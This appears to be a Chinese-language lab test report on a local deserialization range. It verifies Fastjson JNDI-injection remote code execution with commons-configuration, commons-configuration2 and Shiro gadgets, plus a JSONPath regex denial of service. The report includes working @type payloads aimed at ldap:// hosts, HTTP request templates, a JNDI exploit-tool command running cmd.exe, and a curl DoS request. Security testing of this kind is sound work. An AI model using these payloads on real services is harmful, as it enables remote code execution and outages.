# Fastjson 边界版本专项测试报告

- 测试时间：2026-07-11
- 资料来源：`<TOOL_DIR>\FastJsonParty-main\Fastjson全版本检测及利用-Poc.md`
- 靶场地址：`http://127.0.0.1:7070`
- JDK：`1.8.0_191`
- 安全边界：JNDI 实际利用只通过本地 JNDI 工具写入项目 `poc-temp\write` 下的 proof 文件，不触碰系统目录；DoS 测试只做 3 秒受控超时，不做长时间压测。

## 测试结论

| 编号 | 文档版本范围 | 实测版本 | POC | 依赖 | 结果 |
|:--|:--|:--|:--|:--|:--|
| B-01 | `Fastjson <=1.2.60` | `1.2.60` | `commons-configuration 1.x JNDIConfiguration` | `commons-configuration:1.10` | RCE 成功，写入 proof |
| B-02 | `Fastjson <=1.2.61` | `1.2.61` | `commons-configuration2 JNDIConfiguration` | `commons-configuration2:2.8.0` | RCE 成功，写入 proof |
| B-03 | `Fastjson <=1.2.67` | `1.2.67` | `Shiro JndiObjectFactory` | `shiro-core:1.5.2` | RCE 成功，写入 proof |
| B-04 | `Fastjson 1.2.36~1.2.62` | `1.2.62` | `JSONPath 正则 DoS` | 无额外依赖 | 3 秒受控超时，服务保持可访问 |

## 新增依赖

已在 `pom.xml` 中加入：

```xml
<dependency>
    <groupId>commons-configuration</groupId>
    <artifactId>commons-configuration</artifactId>
    <version>1.10</version>
</dependency>

<dependency>
    <groupId>org.apache.commons</groupId>
    <artifactId>commons-configuration2</artifactId>
    <version>2.8.0</version>
</dependency>

<dependency>
    <groupId>org.apache.shiro</groupId>
    <artifactId>shiro-core</artifactId>
    <version>1.5.2</version>
</dependency>
```

## B-01：Fastjson <=1.2.60 commons-configuration 1.x

知识文档原始 POC：

```json
{"@type":"org.apache.commons.configuration.JNDIConfiguration","prefix":"ldap://<REDACTED_IP>:1389/msy62c"}
```

当前靶场 `/api/parse` 端点中，仅设置 `prefix` 会实例化对象，但不会立即访问 JNDI。实测需要通过 `$ref` 访问 `baseContext` getter 触发连接。

靶场可用请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json

<将 src\main\resources\static\payloads\v160-commons-config-jndi.json 的完整内容粘贴到这里>
```

前置工具：

```powershell
<JDK8_HOME>\bin\java.exe -jar <TOOL_DIR>\JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar -C "cmd.exe /c echo FASTJSON_V160_JNDI_RCE_PROOF_20260711><LEGACY_PROJECT_ROOT>/poc-temp/write/v160-jndi-rce-proof.txt" -A 127.0.0.1
```

预期结果：

- 将工具输出的高版本绕过 RMI 链填入 payload，例如 `rmi://127.0.0.1:1099/por57i`。
- 写入 `poc-temp\write\v160-jndi-rce-proof.txt`。
- HTTP 端可能返回 `write javaBean error`，这是 JNDI 返回对象后类型处理阶段的正常错误。

实际结果：

- `1.2.60` 下通过 `rmi://127.0.0.1:1099/por57i` 完成实际利用。
- proof 文件：`poc-temp\write\v160-jndi-rce-proof.txt`
- proof 内容：`FASTJSON_V160_JNDI_RCE_PROOF_20260711`
- HTTP 返回 `class org.apache.commons.configuration.JNDIConfiguration` 相关错误。

结论：RCE 成功。

## B-02：Fastjson <=1.2.61 commons-configuration2

知识文档原始 POC：

```json
{"@type":"org.apache.commons.configuration2.JNDIConfiguration","prefix":"ldap://<REDACTED_IP>:1389/msy62c"}
```

当前靶场同样需要通过 `$ref` 访问 `baseContext` getter。

靶场可用请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json

<将 src\main\resources\static\payloads\v161-commons-config2-jndi.json 的完整内容粘贴到这里>
```

预期结果：

- 启动 JNDI 工具并将高版本绕过 RMI 链填入 payload。
- 写入 `poc-temp\write\v161-jndi-rce-proof.txt`。
- HTTP 端可能返回 `write javaBean error`。

实际结果：

- `1.2.61` 下通过 `rmi://127.0.0.1:1099/sxykuh` 完成实际利用。
- proof 文件：`poc-temp\write\v161-jndi-rce-proof.txt`
- proof 内容：`FASTJSON_V161_JNDI_RCE_PROOF_20260711`
- HTTP 返回 `class org.apache.commons.configuration2.JNDIConfiguration` 相关错误。

结论：RCE 成功。

## B-03：Fastjson <=1.2.67 Shiro JNDI

知识文档 POC：

```json
{
  "@type":"org.apache.shiro.jndi.JndiObjectFactory",
  "resourceName":"ldap://<REDACTED_IP>:1389/y0drfh",
  "instance":{"$ref":"$.instance"}
}
```

靶场可用请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json

<将 src\main\resources\static\payloads\v167-shiro-jndi.json 的完整内容粘贴到这里>
```

预期结果：

- 启动 JNDI 工具并将高版本绕过 RMI 链填入 payload。
- 写入 `poc-temp\write\v167-shiro-jndi-rce-proof.txt`。
- HTTP 响应中 `parsedType` 可能为 `org.apache.shiro.jndi.JndiObjectFactory`。

实际结果：

```text
fastjsonVersion=1.2.67
success=true
parsedType=org.apache.shiro.jndi.JndiObjectFactory
proof=poc-temp\write\v167-shiro-jndi-rce-proof.txt
proofContent=FASTJSON_V167_SHIRO_JNDI_RCE_PROOF_20260711
```

结论：RCE 成功。

## B-04：Fastjson 1.2.36~1.2.62 正则 DoS

知识文档 POC：

```json
{"regex":{"$ref":"$[blue rlike '^[a-zA-Z]+(([a-zA-Z ])?[a-zA-Z]*)*$']"},"blue":"aaaaaaaaaaaaaaaaaaaaaaaaaaaa!"}
```

靶场可用请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json

<将 src\main\resources\static\payloads\v136-regex-dos.json 的完整内容粘贴到这里>
```

安全测试方式：

```powershell
curl.exe --max-time 3 -H "Content-Type: application/json" --data-binary "@src\main\resources\static\payloads\v136-regex-dos.json" http://127.0.0.1:7070/api/parse
```

实际结果：

- `1.2.62` 下请求达到 3 秒超时。
- 超时后 `/api/info` 仍可访问。

结论：受控验证成功。页面中必须提示该 POC 可能造成 CPU 占用，不建议长时间压测。

## 页面集成

已新增页面标签：

- `1.2.60 JNDIConfiguration`
- `1.2.61 JNDIConfiguration2`
- `1.2.67 Shiro JNDI`
- `1.2.36~1.2.62 DoS`

已新增静态 payload：

- `src\main\resources\static\payloads\v160-commons-config-jndi.json`
- `src\main\resources\static\payloads\v161-commons-config2-jndi.json`
- `src\main\resources\static\payloads\v167-shiro-jndi.json`
- `src\main\resources\static\payloads\v136-regex-dos.json`
